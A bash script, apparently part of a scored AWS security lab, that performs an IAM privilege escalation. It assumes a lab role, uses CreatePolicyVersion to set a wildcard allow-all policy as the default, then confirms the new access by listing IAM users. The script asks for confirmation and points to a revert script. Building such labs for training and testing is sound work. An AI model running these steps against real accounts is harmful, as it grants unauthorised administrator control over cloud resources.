#!/usr/bin/env bash
# S1 attack: a role rewrites a policy attached to itself to grant AdministratorAccess.
# See scenarios/GROUND_TRUTH.md for the path and scenarios/ground_truth.json for scoring.
#
# Requires: your `lab-operator` AWS CLI credentials configured (this lab trusts lab-operator to
# assume every start role), and terraform/baseline already applied.
#
# What it does, in order:
#   1. Assumes lab-s1-start (temporary credentials, nothing written to disk).
#   2. As that role, calls iam:CreatePolicyVersion on lab-s1-dev-policy with a document that
#      allows "*" on "*", and sets it as the default version.
#   3. Proves escalation by calling sts:get-caller-identity and iam:list-users AS lab-s1-start,
#      which the role could not do before step 2.
#   4. Prints the exact command to revert (scripts/revert never runs automatically).
#
# This only touches resources this lab created. It does not read, use, or print any credential
# value beyond what each AWS CLI call needs to run; nothing is saved to a file.
set -euo pipefail

region=${AWS_REGION:-us-east-1}
account_id=$(aws sts get-caller-identity --query Account --output text)
role_arn="arn:aws:iam::${account_id}:role/lab-s1-start"
policy_arn="arn:aws:iam::${account_id}:policy/lab-s1-dev-policy"

echo "Account:      $account_id"
echo "Target role:  $role_arn"
echo "Target policy:$policy_arn"
echo
read -r -p "This will attach a wildcard-admin policy version in YOUR lab account. Continue? [y/N] " ans
[[ "$ans" == "y" || "$ans" == "Y" ]] || { echo "aborted"; exit 1; }

echo "== Step 1: assume lab-s1-start =="
creds=$(aws sts assume-role --role-arn "$role_arn" --role-session-name s1-attack \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
read -r ak sk st <<<"$creds"
export AWS_ACCESS_KEY_ID=$ak AWS_SECRET_ACCESS_KEY=$sk AWS_SESSION_TOKEN=$st
echo "ok: assumed $role_arn"

echo "== Step 2: before escalation, prove the role cannot list users =="
if aws iam list-users --region "$region" >/dev/null 2>&1; then
  echo "WARNING: lab-s1-start can already list users before the attack. Investigate before continuing."
else
  echo "ok: denied, as expected"
fi

echo "== Step 3: rewrite lab-s1-dev-policy to allow * on * =="
admin_doc='{"Version":"2012-10-17","Statement":[{"Sid":"EscalatedFullAccess","Effect":"Allow","Action":"*","Resource":"*"}]}'
aws iam create-policy-version --policy-arn "$policy_arn" \
  --policy-document "$admin_doc" --set-as-default --region "$region" >/dev/null
echo "ok: new default policy version created"

echo "== Step 4: prove escalation: list IAM users AS lab-s1-start =="
# IAM policy changes are eventually consistent; AWS's own guidance says this can take a few
# minutes in rare cases, so retry instead of checking once.
ok=0
for i in 1 2 3 4 5 6; do
  if aws iam list-users --region "$region" --query 'Users[].UserName' --output text 2>/tmp/s1_err; then
    ok=1
    break
  fi
  echo "  not yet (attempt $i/6): $(tail -1 /tmp/s1_err)"
  sleep 10
done
rm -f /tmp/s1_err
if [ "$ok" = 1 ]; then
  echo "ESCALATION CONFIRMED: lab-s1-start can now list IAM users."
else
  echo "STILL DENIED after ~60s. Either the propagation is unusually slow (rerun the check later"
  echo "with: AWS_ACCESS_KEY_ID=... aws iam list-users), or something else is blocking it."
fi

unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
echo
echo "== Done. To revert, run: =="
echo "  attacks/revert_policy_version.sh lab-s1-dev-policy"
